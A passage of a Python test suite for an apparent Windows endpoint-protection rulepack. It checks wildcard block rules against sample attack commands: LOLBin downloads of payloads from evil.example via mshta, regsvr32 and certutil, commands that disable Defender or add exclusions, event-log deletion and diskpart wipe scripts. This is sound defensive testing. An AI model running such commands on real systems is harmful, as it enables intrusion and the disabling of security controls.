    # the wildcard now covers both legacy NisSrv.exe and modern WdNisSrv.exe.
    pa_blocks = [
        r for r in rules if r["type"] == "process_access" and r["action"] == "block"
    ]
    nis_rows = [
        r for r in pa_blocks
        if r["caller"] == "*" and r["target"].lower() == "*nissrv.exe"
    ]
    assert [r["access_mask"] for r in nis_rows] == [rp.PROCESS_STRIP_MASK]
    assert not any(
        r["caller"] == "*" and r["target"].lower() == "nissrv.exe"
        and r["access_mask"] == rp.INJECTION_TARGET_MASK
        for r in pa_blocks
    )
    assert fnmatch.fnmatchcase("nissrv.exe", "*nissrv.exe")
    assert fnmatch.fnmatchcase("wdnissrv.exe", "*nissrv.exe")
    assert not fnmatch.fnmatchcase("not-nis-related.exe", "*nissrv.exe")

    # 3) Defender Disable* value writes in machine policies/product keys are
    # blocked (set_value only; reads/re-enable deletion and non-Disable values
    # stay unaffected).
    reg_blocks = [
        r for r in rules if r["type"] == "registry" and r["action"] == "block"
    ]
    defender = [
        r for r in reg_blocks
        if r["target"].lower() == r"hklm\software\*microsoft\windows defender*"
        and str(r.get("value", "")).lower() == "disable*"
    ]
    assert len(defender) == 1
    assert defender[0]["operations"] == ["set_value"]
    target_pat = defender[0]["target"].lower()
    value_pat = defender[0]["value"].lower()
    for target in (
        r"hklm\software\policies\microsoft\windows defender",
        r"hklm\software\policies\microsoft\windows defender\real-time protection",
        r"hklm\software\microsoft\windows defender",
        r"hklm\software\wow6432node\microsoft\windows defender",
    ):
        assert fnmatch.fnmatchcase(target, target_pat), target
    for value in ("disableantispyware", "disablerealtimemonitoring",
                  "disablebehaviormonitoring", "disableioavprotection"):
        assert fnmatch.fnmatchcase(value, value_pat), value
    for value in ("puaprotection", "exclusions", "submitSamplesConsent".lower()):
        assert not fnmatch.fnmatchcase(value, value_pat), value
    assert not fnmatch.fnmatchcase(
        r"hklm\software\microsoft\windows\currentversion\policies\explorer",
        target_pat)


def test_batch_122_deep_rule_optimization_fusions_and_gap_closure() -> None:
    """Driver-semantics checks for the deep 1.22 rulepack optimization.

    Uses the same one-way separator wildcard semantics as DreamAVApiGuard
    1.7.3+ (a backslash in the rule matches '\\' or '/' in the text, while a
    literal '/' in the rule only matches '/').
    """
    import fnmatch

    def wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    rules = _rules()
    assert len(rules) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 436
    assert ag.MAX_RULES - len(normalized) == 76
    assert ag.MAX_OWNER_RULES - len(normalized) == 44

    pc_blocks = {
        (r["caller"].lower(), r["target"].lower(), r["value"].lower())
        for r in rules if r["type"] == "process_create" and r["action"] == "block"
    }

    # 1) 1.7.3 one-way separator semantics make the old URL-specific rules
    # strict subsets of *\\* / *urlcache*\\*; removing them frees 3 slots with
    # no coverage loss (URL "//" is matched by a rule "\\", UNC by "\\\\").
    for removed in (
        ("*", "mshta.exe", "*://*"),
        ("*", "regsvr32.exe", "*?i:*://*"),
        ("*", "certutil.exe", "*urlcache*://*"),
    ):
        assert removed not in pc_blocks, removed
    for pattern, command in (
        (r"*\\*", "mshta https://evil.example/x.hta"),
        (r"*\\*", "mshta http://evil.example/x.hta"),
        (r"*\\*", "mshta ftp://evil.example/x.hta"),
        (r"*\\*", "mshta file://evil.example/x.hta"),
        (r"*\\*", r"mshta \\server\share\x.hta"),
        (r"*\\*", 'regsvr32 /i:"https://evil.example/a.sct" scrobj.dll'),
        (r"*\\*", "regsvr32 -i:ftp://evil.example/a.sct scrobj.dll"),
        (r"*\\*", r"regsvr32 \\server\share\x.dll"),
        (r"*urlcache*\\*", "certutil -urlcache -f http://evil.example/a.exe a.exe"),
        (r"*urlcache*\\*", "certutil -urlcache -split -f https://evil.example/a.exe"),
        (r"*urlcache*\\*", r"certutil -urlcache -f \\server\share\a.exe a.exe"),
    ):
        assert wc(pattern, command), (pattern, command)
    assert not wc(r"*\\*", r"mshta C:\Users\a\x.hta")
    assert not wc(r"*\\*", r"regsvr32 /i:C:\Windows\a.scr scrobj.dll")
    assert not wc(r"*urlcache*\\*", "certutil -hashfile C:\\Windows\\notepad.exe SHA256")
    # Script hosts now use *://* instead of *\\* so ordinary WSH switches such
    # as //nologo, //B and //E:jscript are no longer false positives, while
    # remote URL scripts stay blocked.
    assert ("*", "*script.exe", "*://*") in pc_blocks
    assert ("*", "*script.exe", r"*\\*") not in pc_blocks
    for cmd in (
        "wscript https://evil.example/a.js",
        "cscript http://evil.example/a.vbs",
        "wscript file://server/share/a.js",
    ):
        assert wc(r"*://*", cmd), cmd
    for benign in (
        "cscript //nologo C:\\Jobs\\cleanup.vbs",
        "wscript //B C:\\Jobs\\start.js",
        "cscript //E:jscript C:\\Jobs\\logon.js",
    ):
        assert not wc(r"*://*", benign), benign

    # 2) Registry delete_key protection for 12 security/network/audit service
    # keys replaces 8 command-line sc delete rules and closes reg delete /
    # PowerShell Remove-Item / DeleteService bypasses.
    services = (
        "WinDefend", "WdNisSvc", "WdFilter", "WdNisDrv", "Sense", "mpssvc",
        "wscsvc", "AppIDSvc", "EventLog", "BFE", "SecurityHealthService",
        "TrustedInstaller",
    )
    reg_blocks = [r for r in rules if r["type"] == "registry" and r["action"] == "block"]
    delete_key_blocks = {
        r["target"].lower() for r in reg_blocks
        if r["operations"] == ["delete_key"]
    }
    for service in services:
        target = fr"hklm\system\*controlset*\services\{service.lower()}"
        assert target in delete_key_blocks, service
        assert not any(
            c == "*" and t == "sc.exe" and "delete" in v and service.lower() in v
            for c, t, v in pc_blocks
        ), service
    assert len(delete_key_blocks) == 12
    dk_normalized = [
        r for r in normalized
        if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
        and r.get("operations") == 8  # DREAMAV_APIG_REG_OP_DELETE_KEY
    ]
    assert len(dk_normalized) == 12
    # Value-specific Start blocks remain set/delete-value only so Start=auto
    # repair is not blocked and delete_key is handled by the dedicated rules.
    start_blocks = {
        (r["target"].lower(), r["value"].lower(), tuple(r["operations"]))
        for r in reg_blocks
    }
    for service in ("windefend", "wdnissvc", "wdfilter", "wdnisdrv", "sense",
                    "mpssvc", "wscsvc", "appidsvc", "eventlog", "bfe",
                    "securityhealthservice", "trustedinstaller"):
        assert (fr"hklm\system\*controlset*\services\{service}",
                "start", ("set_value", "delete_value")) in start_blocks, service

    # 3) Per-user and machine file-class command handlers are fused into a
    # single native registry pattern per class covering HKLM, every user SID
    # and both 32-bit registry views.
    classes = ("ms-settings", "mscfile", "exefile", "batfile", "cmdfile",
               "comfile", "piffile", "scrfile", "ms-msdt", "search-ms", "Folder")
    raw_reg_blocks = {
        (r["target"].lower(), str(r.get("value", "")).lower(),
         tuple(r["operations"]) if isinstance(r["operations"], list)
         else (r["operations"],))
        for r in reg_blocks
    }
    norm_targets = [r["target"].lower() for r in normalized
                    if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK]
    for cls in classes:
        cls_l = cls.lower()
        raw = (fr"\registry\*\*software\*classes\*{cls_l}\shell\*\command"
               if cls_l == "exefile"
               else fr"\registry\*\*software\*classes\*{cls_l}\shell\open\command")
        assert (raw, "", ("all",)) in raw_reg_blocks, cls
        assert raw in norm_targets, cls
        for path in (
            fr"\Registry\Machine\SOFTWARE\Classes\{cls}\Shell\Open\command",
            fr"\Registry\User\S-1-5-21-1\Software\Classes\{cls}\Shell\Open\command",
            fr"\Registry\Machine\SOFTWARE\WOW6432Node\Classes\{cls}\Shell\Open\command",
            fr"\Registry\Machine\SOFTWARE\Classes\WOW6432Node\{cls}\Shell\Open\command",
        ):
            assert wc(raw, path), (cls, path)
        assert not wc(raw, fr"\Registry\Machine\SOFTWARE\Classes\unrelatedclass\Shell\Open\command")
    # Per-user classes were folded into the fused machine/HKU rules.
    assert not any(t.startswith(r"hku\*\software\classes") for t in norm_targets)
    # Safe per-user association values / UserChoice untouched.
    assert not any("userchoice" in t for t in norm_targets)
    assert not any("batfile\\shell\\edit" in t for t in norm_targets)

    # 4) WdNisSvc stop paths + WdFilter/WdNisDrv Start coverage.
    for target, value in (
        ("sc.exe", "*stop*wdnis*"),
        ("net*.exe", "*stop*wdnis*"),
        ("p*w*sh*.exe", "*stop-service*wdnis*"),
    ):
        assert ("*", target, value) in pc_blocks, (target, value)
    assert fnmatch.fnmatchcase("sc stop wdnissvc", "*stop*wdnis*")
    assert fnmatch.fnmatchcase("net stop wdnissvc", "*stop*wdnis*")
    assert fnmatch.fnmatchcase("powershell stop-service -name wdnissvc", "*stop-service*wdnis*")
    for benign in ("sc query WdNisSvc", "sc qc WdNisSvc",
                   "powershell Get-Service WdNisSvc"):
        assert not any(
            fnmatch.fnmatchcase(benign.lower(), pat)
            for caller, tgt, pat in pc_blocks if caller == "*" and tgt in (
                "sc.exe", "net*.exe", "p*w*sh*.exe")
        ), benign

    # 5) Defender display-name bypass fixed by defend* (no 'w' required before
    # "defender"): Microsoft Defender Antivirus Service was missed before.
    assert ("*", "net*.exe", "*stop*defend*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*defend*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*defend*stop*") in pc_blocks
    # Startup demotion rules were retired in 1.23; ControlSet wildcard Start
    # registry blocks enforce them at SCM commit time.
    for retired in (
        "*set-service*defend*disabled*", "*set-service*disabled*defend*",
        "*set-service*defend*manual*", "*set-service*manual*defend*",
    ):
        assert ("*", "p*w*sh*.exe", retired) not in pc_blocks, retired
    for cmd, pat in (
        ('net stop "Microsoft Defender Antivirus Service"', "*stop*defend*"),
        ('net stop "Windows Defender Antivirus Service"', "*stop*defend*"),
        ("powershell Stop-Service -DisplayName 'Microsoft Defender Antivirus Service' -Force",
         "*stop-service*defend*"),
        ("powershell Set-Service -DisplayName 'Microsoft Defender Antivirus Service' -StartupType Stop",
         "*set-service*defend*stop*"),
    ):
        assert fnmatch.fnmatchcase(cmd.lower(), pat), (cmd, pat)
    for benign in (
        "powershell Set-Service -Name WinDefend -StartupType Automatic",
        "powershell Get-Service -Name WinDefend",
        "powershell Get-Service -DisplayName 'Microsoft Defender Antivirus Service'",
        "net start WinDefend",
    ):
        assert not any(
            fnmatch.fnmatchcase(benign.lower(), pat)
            for caller, tgt, pat in pc_blocks
            if caller == "*" and tgt in ("net*.exe", "p*w*sh*.exe")
            and ("defend" in pat or "stop" in pat)
        ), benign

    # 6) Fused caller/path rules keep all original staging paths and broaden
    # to any user profile/Temp directory; trusted system callers stay allowed.
    for caller_pat in (r"*\users\*", r"*\temp\*"):
        assert wc(caller_pat, r"C:\Users\bob\Downloads\x.exe") or caller_pat.endswith(r"\temp\*")
    assert wc(r"*\users\*", r"C:\Users\bob\Downloads\x.exe")
    assert wc(r"*\users\*", r"C:\Users\Public\x.exe")
    assert wc(r"*\users\*", r"C:\Users\bob\AppData\Local\x.exe")
    assert wc(r"*\users\*", r"C:\Users\bob\Desktop\x.exe")
    assert wc(r"*\temp\*", r"C:\Windows\Temp\x.exe")
    assert wc(r"*\temp\*", r"C:\Users\bob\AppData\Local\Temp\x.exe")
    assert not wc(r"*\users\*", r"C:\Windows\System32\x.exe")
    assert not wc(r"*\temp\*", r"C:\Program Files\App\x.exe")
    for tool in ("mountvol.exe", "bootrec.exe", "bcdboot.exe", "diskpart.exe",
                 "bootsect.exe", "netsh.exe"):
        callers = {c for c, t, _ in pc_blocks if t == tool}
        for old_caller in (r"*\downloads\*", r"*\users\public\*",
                           r"*\appdata\*"):
            assert old_caller not in callers, (tool, old_caller)
        assert r"*\users\*" in callers and r"*\temp\*" in callers, tool
    for target, value in (
        ("sc.exe", r"*binpath*\users\*"),
        ("sc.exe", r"*binpath*\windows\temp\*"),
    ):
        assert ("*", target, value) in pc_blocks, (target, value)
    assert wc(r"*binpath*\users\*", r"sc create x binpath= C:\Users\Public\a.exe")
    assert wc(r"*binpath*\users\*", r"sc create x binpath= C:\Users\bob\Downloads\a.exe")
    assert wc(r"*binpath*\users\*", r"sc create x binpath= C:\Users\bob\AppData\a.exe")
    assert wc(r"*binpath*\windows\temp\*", r"sc create x binpath= C:\Windows\Temp\a.exe")
    assert not wc(r"*binpath*\users\*", r"sc create x binpath= C:\Program Files\a.exe")
    assert not wc(r"*binpath*\windows\temp\*", r"sc create x binpath= C:\Program Files\a.exe")

    # mshta path fusion covers Public/Downloads/AppData/Windows Temp + ProgramData.
    for value in (r"*\users\*", r"*\temp\*", r"*\programdata\*"):
        assert ("*", "mshta.exe", value) in pc_blocks, value
    for path in (
        r"C:\Users\Public\x.hta",
        r"C:\Users\bob\Downloads\x.hta",
        r"C:\Users\bob\AppData\Roaming\x.hta",
        r"C:\Windows\Temp\x.hta",
        r"C:\Users\bob\AppData\Local\Temp\x.hta",
        r"C:\ProgramData\x.hta",
    ):
        assert any(
            wc(pat, "mshta " + path)
            for caller, tgt, pat in pc_blocks
            if caller == "*" and tgt == "mshta.exe" and pat.startswith("*\\")
        ), path
    assert not any(
        wc(pat, r"mshta C:\Windows\System32\x.hta")
        for caller, tgt, pat in pc_blocks
        if caller == "*" and tgt == "mshta.exe" and pat.startswith("*\\")
    )

    # diskpart /s script path fusion + UNC.
    for value in (r"* /s *\users\*", r"* /s *\temp\*", r"* /s *\\*"):
        assert ("*", "diskpart.exe", value) in pc_blocks, value
    for cmd in (
        r"diskpart /s C:\Users\bob\Downloads\wipe.txt",
        r"diskpart /s C:\Users\Public\wipe.txt",
        r"diskpart /s C:\Users\bob\AppData\Local\Temp\wipe.txt",
        r"diskpart /s C:\Windows\Temp\wipe.txt",
        r"diskpart /s \\server\share\wipe.txt",
        r"diskpart /s http://evil.example/wipe.txt",
    ):
        assert any(
            wc(pat, cmd)
            for caller, tgt, pat in pc_blocks
            if caller == "*" and tgt == "diskpart.exe" and pat.startswith("* /s")
        ), cmd
    assert not any(
        wc(pat, r"diskpart /s C:\Windows\System32\wipe.txt")
        for caller, tgt, pat in pc_blocks
        if caller == "*" and tgt == "diskpart.exe" and pat.startswith("* /s")
    )

    # regsvr32 Temp staging block (Windows Temp and user Temp).
    assert ("*", "regsvr32.exe", r"*\temp\*") in pc_blocks
    assert wc(r"*\temp\*", r"regsvr32 C:\Windows\Temp\a.dll")
    assert wc(r"*\temp\*", r"regsvr32 C:\Users\bob\AppData\Local\Temp\a.dll")
    assert not wc(r"*\temp\*", r"regsvr32 C:\Program Files\App\a.dll")

    # 7) Set-MpPreference boolean bypass "-DisableX:1" / " 1" fused into a
    # single *1* rule alongside *true*; "$false" and "0" stay unaffected.
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*1*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*true*") in pc_blocks
    assert not any(
        tgt == "p*w*sh*.exe" and "set-mppreference" in pat
        and (pat.endswith("*:1*") or pat.endswith("* 1*"))
        for _, tgt, pat in pc_blocks
    )
    for cmd in (
        "powershell -command set-mppreference -disablerealtimemonitoring:1",
        "powershell -command set-mppreference -disablerealtimemonitoring 1",
    ):
        assert fnmatch.fnmatchcase(cmd, "*set-mppreference*-disable*1*")
    for benign in (
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring:$false",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring:0",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring 0",
        "powershell -Command Get-MpPreference",
    ):
        assert not fnmatch.fnmatchcase(benign.lower(), "*set-mppreference*-disable*1*")
        assert not fnmatch.fnmatchcase(benign.lower(), "*set-mppreference*-disable*true*")

    # 8) Remove-EventLog core logs + PowerShell Defender scheduled tasks.
    for logname in ("security", "system", "application"):
        assert ("*", "p*w*sh*.exe", f"*remove-eventlog*{logname}*") in pc_blocks
    assert fnmatch.fnmatchcase(
        "powershell remove-eventlog -logname security", "*remove-eventlog*security*")
    assert not fnmatch.fnmatchcase(
        "powershell remove-eventlog -source contosoapp", "*remove-eventlog*security*")
    for pat in ("*disable-scheduledtask*defender*", "*unregister-scheduledtask*defender*"):
        assert ("*", "p*w*sh*.exe", pat) in pc_blocks, pat
    assert fnmatch.fnmatchcase(
        "powershell disable-scheduledtask -taskname 'windows defender scheduled scan'",
        "*disable-scheduledtask*defender*")
    assert fnmatch.fnmatchcase(
        r"powershell unregister-scheduledtask -taskpath '\microsoft\windows\windows defender\' -taskname 'windows defender scheduled scan'",
        "*unregister-scheduledtask*defender*")
    assert not fnmatch.fnmatchcase(
        "powershell disable-scheduledtask -taskname 'contosoupdater'",
        "*disable-scheduledtask*defender*")

def test_batch_123_controlset_fix_rule_fusion_and_gap_closure() -> None:
    """1.23 deep optimization: ControlSet alias fix, 52-rule startup fusion,
    native multi-view registry class handlers and new detection/FP guards."""

    def wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    rules = _rules()
    assert len(rules) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 436
    assert ag.MAX_RULES - len(normalized) == 76
    assert ag.MAX_OWNER_RULES - len(normalized) == 44

    # 1) The driver matches raw CmCallbackGetKeyObjectIDEx paths
    # (\Registry\Machine\SYSTEM\ControlSetNNN\...), so every registry rule must
    # use the ControlSet wildcard instead of the CurrentControlSet alias.
    assert not any("currentcontrolset" in str(r["target"]).lower()
                   for r in rules if r["type"] == "registry")
    controlset_rules = [r for r in rules if "controlset" in str(r["target"]).lower()]
    assert len(controlset_rules) == 47
    assert all("*controlset*" in str(r["target"]).lower() for r in controlset_rules)
    assert not any("currentcontrolset" in str(r["target"]).lower()
                   for r in normalized if r["type"] == ag.RULE_REGISTRY)
    norm_registry = [r for r in normalized if r["type"] == ag.RULE_REGISTRY]
    start_rule = next(
        r for r in norm_registry
        if r["action"] == ag.ACTION_BLOCK and r["value"] == "Start"
        and str(r["target"]).lower().endswith(r"\services\windefend")
    )
    start_pattern = str(start_rule["target"]).lower()
    assert start_pattern == r"\registry\machine\system\*controlset*\services\windefend"
    for cs in ("ControlSet001", "ControlSet002", "ControlSet003", "CurrentControlSet"):
        assert wc(start_pattern, fr"\Registry\Machine\SYSTEM\{cs}\Services\WinDefend")
    assert not wc(start_pattern, r"\Registry\Machine\SYSTEM\ControlSet001\Services\WinDefendX")
    assert not wc(start_pattern, r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\Other")

    lsa_rule = next(
        r for r in norm_registry
        if r["action"] == ag.ACTION_BLOCK and str(r["target"]).lower().endswith(r"\control\lsa")
        and str(r.get("value", "")).lower() == "runasppl*"
    )
    assert wc(str(lsa_rule["target"]),
              r"\Registry\Machine\SYSTEM\ControlSet001\Control\Lsa")
    assert wc(str(lsa_rule["target"]),
              r"\Registry\Machine\SYSTEM\CurrentControlSet\Control\Lsa")

    dk_rule = next(
        r for r in norm_registry
        if r["action"] == ag.ACTION_BLOCK and r.get("operations") == 8
        and str(r["target"]).lower().endswith(r"\services\trustedinstaller")
    )
    for cs in ("ControlSet001", "CurrentControlSet"):
        assert wc(str(dk_rule["target"]),
                  fr"\Registry\Machine\SYSTEM\{cs}\Services\TrustedInstaller")

    wd_mon = next(
        r for r in norm_registry
        if r["action"] == ag.ACTION_MONITOR
        and str(r["target"]).lower().endswith(r"\services\w*d*")
    )
    assert "*controlset*" in str(wd_mon["target"]).lower()
    assert wc(str(wd_mon["target"]),
              r"\Registry\Machine\SYSTEM\ControlSet001\Services\WdFilter")
    assert wc(str(wd_mon["target"]),
              r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\WinDefend")

    # 2) Startup demotion is enforced by the 12 ControlSet Start blocks; all 52
    # duplicate sc config / Set-Service disabled/manual command rules are gone.
    start_blocks = [r for r in rules if r["type"] == "registry"
                    and r["action"] == "block" and r["value"] == "Start"]
    assert len(start_blocks) == 12
    for service in ("windefend", "wdnissvc", "wdfilter", "wdnisdrv", "sense",
                    "mpssvc", "wscsvc", "appidsvc", "eventlog", "bfe",
                    "securityhealthservice", "trustedinstaller"):
        row = next(r for r in start_blocks
                   if r["target"].lower() == fr"hklm\system\*controlset*\services\{service}")
        assert row["operations"] == ["set_value", "delete_value"]
    pc_blocks = [r for r in rules if r["type"] == "process_create"
                 and r["action"] == "block"]
    pc_set = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
              for r in pc_blocks}
    for row in pc_blocks:
        value = str(row.get("value", "")).lower()
        target = str(row["target"]).lower()
        if target == "sc.exe":
            assert "config" not in value and "start*=" not in value, row
        if target == "p*w*sh*.exe":
            assert not ("set-service" in value
                        and ("disabled" in value or "manual" in value)), row
    ps_stop = sorted(r["target"].lower() for r in pc_blocks
                     if "set-service" in r["value"].lower())
    assert len(ps_stop) == 9
    for pattern in (
        "*set-service*defend*stop*",
        "*set-service*mpssvc*stop*",
        "*set-service*wscsvc*stop*",
        "*set-service*sense*stop*",
        "*set-service*app*id*stop*",
        "*set-service*event*log*stop*",
        "*set-service*bfe*stop*",
        "*set-service*security*service*stop*",
    ):
        assert ("*", "p*w*sh*.exe", pattern) in pc_set, pattern
    assert ("*", "p*w*sh*.exe", "*set-service*base filtering engine*stop*") in pc_set
    assert sum(1 for r in pc_blocks if r["target"].lower() == "sc.exe") == 17

    # 3) File-class command handlers fused to one native pattern per class,
    # covering HKLM, every user SID and both 32-bit views; HU class blocks gone.
    classes = ("ms-settings", "mscfile", "exefile", "batfile", "cmdfile",
               "comfile", "piffile", "scrfile", "ms-msdt", "search-ms", "folder")
    raw_blocks = {
        (r["target"].lower(), str(r.get("value", "")).lower(),
         tuple(r["operations"]) if isinstance(r["operations"], list)
         else (r["operations"],))
        for r in rules if r["type"] == "registry" and r["action"] == "block"
    }
    for cls in classes:
        raw = (rf"\registry\*\*software\*classes\*{cls}\shell\*\command"
               if cls == "exefile"
               else rf"\registry\*\*software\*classes\*{cls}\shell\open\command")
        assert (raw, "", ("all",)) in raw_blocks, cls
        for path in (
            rf"\Registry\Machine\SOFTWARE\Classes\{cls}\Shell\Open\command",
            rf"\Registry\User\S-1-5-21-1\Software\Classes\{cls}\Shell\Open\command",
            rf"\Registry\Machine\SOFTWARE\WOW6432Node\Classes\{cls}\Shell\Open\command",
            rf"\Registry\Machine\SOFTWARE\Classes\WOW6432Node\{cls}\Shell\Open\command",
        ):
            assert wc(raw, path), (cls, path)
        assert not wc(raw, r"\Registry\Machine\SOFTWARE\Classes\unrelated\Shell\Open\command")
    # Per-user shell command blocks were folded into the fused patterns; the
    # separate per-user CLSID TreatAs block is intentionally retained.
    assert not any(
        str(r["target"]).lower().startswith(r"hku\*\software\classes")
        and "\\shell\\" in str(r["target"]).lower()
        for r in rules if r["type"] == "registry" and r["action"] == "block"
    )
    assert any(str(r["target"]).lower() == r"hku\*\software\classes\clsid\*\treatas"
               for r in rules if r["type"] == "registry" and r["action"] == "block")
    assert wc(rf"\registry\*\*software\*classes\*exefile\shell\*\command",
              r"\Registry\User\S-1-5-21-1\Software\Classes\exefile\Shell\Runas\command")

    # 4) load_key and Run monitor fusions.
    load_rules = [r for r in rules if r["type"] == "registry"
                  and r["action"] == "block"
                  and r.get("operations") == ["load_key"]]
    assert len(load_rules) == 2
    assert {r["value"] for r in load_rules} == {r"*\Temp\*", r"*\Users\*"}
    load_users = next(r["value"] for r in load_rules if "users" in r["value"].lower())
    load_temp = next(r["value"] for r in load_rules if "temp" in r["value"].lower())
    for path in (r"\Users\Public\x.dat", r"\Users\bob\Downloads\x.dat",
                 r"\Users\bob\Desktop\x.dat", r"\Users\bob\AppData\Local\x.dat"):
        assert wc(load_users, path), path
    for path in (r"\Windows\Temp\x.dat", r"\Users\bob\AppData\Local\Temp\x.dat"):
        assert wc(load_temp, path), path
    assert not wc(load_users, r"\Windows\System32\x.dat")
    assert not wc(load_temp, r"\Program Files\App\x.dat")

    run_monitors = [r for r in rules if r["type"] == "registry"
                    and r["action"] == "monitor"
                    and "currentversion" in r["target"].lower()
                    and "run" in r["target"].lower()]
    assert len(run_monitors) == 1
    run_target = run_monitors[0]["target"]
    assert run_target.lower() == r"\registry\*\*software\*microsoft\windows\currentversion\*run*"
    assert run_monitors[0]["operations"] == ["set_value", "delete_value"]
    assert not any(
        str(r["target"]).lower() in (
            r"hklm\software\microsoft\windows\currentversion\*run*",
            r"hku\*\software\microsoft\windows\currentversion\*run*",
            r"\registry\user\*\software\microsoft\windows\currentversion\*run*",
        )
        for r in rules if r["type"] == "registry" and r["action"] == "monitor"
    )
    for path in (
        r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
        r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run",
        r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Explorer\Run",
    ):
        assert wc(run_target, path), path

    # 5) rundll32 script-host fusion catches javascript/vbscript/jscript but
    # not a legitimate script*.dll export call.
    assert ("*", "rundll32.exe", "*script:*") in pc_set
    assert not any(r["target"].lower() == "rundll32.exe"
                   and r.get("value", "").lower() in ("*javascript:*", "*vbscript:*")
                   for r in rules if r["type"] == "process_create"
                   and r["action"] == "block")
    for cmd in (
        "rundll32 javascript:alert(1)",
        "rundll32 vbscript:msgbox(1)",
        "rundll32.exe jscript:alert(1)",
    ):
        assert wc(r"*script:*", cmd), cmd
    assert not wc(r"*script:*", r"rundll32 C:\Windows\System32\script.dll,Entry")

    # 6) Set-MpPreference disable booleans fused to *true* + *1*; exclusions
    # fused to \Users\ + \Temp*.
    mppref_blocks = {
        r["value"].lower() for r in pc_blocks
        if r["target"].lower() == "p*w*sh*.exe"
        and "set-mppreference" in r["value"].lower()
    }
    assert mppref_blocks == {
        "*set-mppreference*-disable*true*",
        "*set-mppreference*-disable*1*",
    }
    for cmd in (
        "powershell Set-MpPreference -DisableRealtimeMonitoring true",
        "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
        'powershell Set-MpPreference -DisableRealtimeMonitoring "true"',
    ):
        assert wc(r"*set-mppreference*-disable*true*", cmd), cmd
    for cmd in (
        "powershell Set-MpPreference -DisableRealtimeMonitoring:1",
        "powershell Set-MpPreference -DisableRealtimeMonitoring 1",
        "powershell Set-MpPreference -DisableRealtimeMonitoring 1".replace(" 1", ":1"),
    ):
        assert wc(r"*set-mppreference*-disable*1*", cmd), cmd
    for cmd in (
        "powershell Set-MpPreference -DisableRealtimeMonitoring:$false",
        "powershell Set-MpPreference -DisableRealtimeMonitoring:0",
        "powershell Set-MpPreference -DisableRealtimeMonitoring 0",
        "powershell Set-MpPreference -DisableRealtimeMonitoring False",
        "powershell Get-MpPreference",
    ):
        assert not wc(r"*set-mppreference*-disable*true*", cmd), cmd
        assert not wc(r"*set-mppreference*-disable*1*", cmd), cmd

    excl_blocks = {
        r["value"].lower() for r in pc_blocks
        if r["target"].lower() == "p*w*sh*.exe"
        and "mppreference*exclusion" in r["value"].lower()
    }
    assert excl_blocks == {
        r"*mppreference*exclusion*\users\*",
        r"*mppreference*exclusion*\temp*",
        r"*mppreference*exclusion*\programdata*",
    }
    for path in (
        r"C:\Users\Public\Corp",
        r"C:\Users\bob\Downloads\x",
        r"C:\Users\bob\AppData\Local\x",
        r"C:\Users\bob\Desktop\x",
    ):
        assert wc(r"*mppreference*exclusion*\users\*",
                  f"powershell Add-MpPreference -ExclusionPath '{path}'"), path
    for path in (r"C:\Windows\Temp", r"C:\Users\bob\AppData\Local\Temp"):
        assert wc(r"*mppreference*exclusion*\temp*",
                  f"powershell Add-MpPreference -ExclusionPath '{path}'"), path
    for path in (r"C:\Program Files\Corp",):
        cmd = f"powershell Add-MpPreference -ExclusionPath '{path}'"
        assert not wc(r"*mppreference*exclusion*\users\*", cmd), path
        assert not wc(r"*mppreference*exclusion*\temp*", cmd), path
        assert not wc(r"*mppreference*exclusion*\programdata*", cmd), path
    programdata_cmd = r"powershell Add-MpPreference -ExclusionPath 'C:\ProgramData\Corp'"
    assert wc(r"*mppreference*exclusion*\programdata*", programdata_cmd)
    assert any(r["type"] == "process_create" and r["action"] == "monitor"
               and "mppreference*exclusion" in r["value"].lower() for r in rules)

    # 7) New detections and tightened FP guards.
    temp_targets = {r["target"].lower() for r in pc_blocks
                    if r["value"].lower() == r"*\temp\*"}
    for target in ("regsvr32.exe", "schtasks.exe", "mshta.exe",
                   "rundll32.exe", "*script.exe"):
        assert target in temp_targets, target
    for cmd in (
        r"rundll32 C:\Windows\Temp\a.dll,Entry",
        r"rundll32 C:\Users\bob\AppData\Local\Temp\a.dll,Entry",
        r"cscript C:\Windows\Temp\a.vbs",
        r"wscript C:\Users\bob\AppData\Local\Temp\a.js",
        r"schtasks /create /tn Upd /tr C:\Windows\Temp\a.exe",
        r"schtasks /create /tn Upd /tr C:\Users\bob\AppData\Local\Temp\a.exe",
    ):
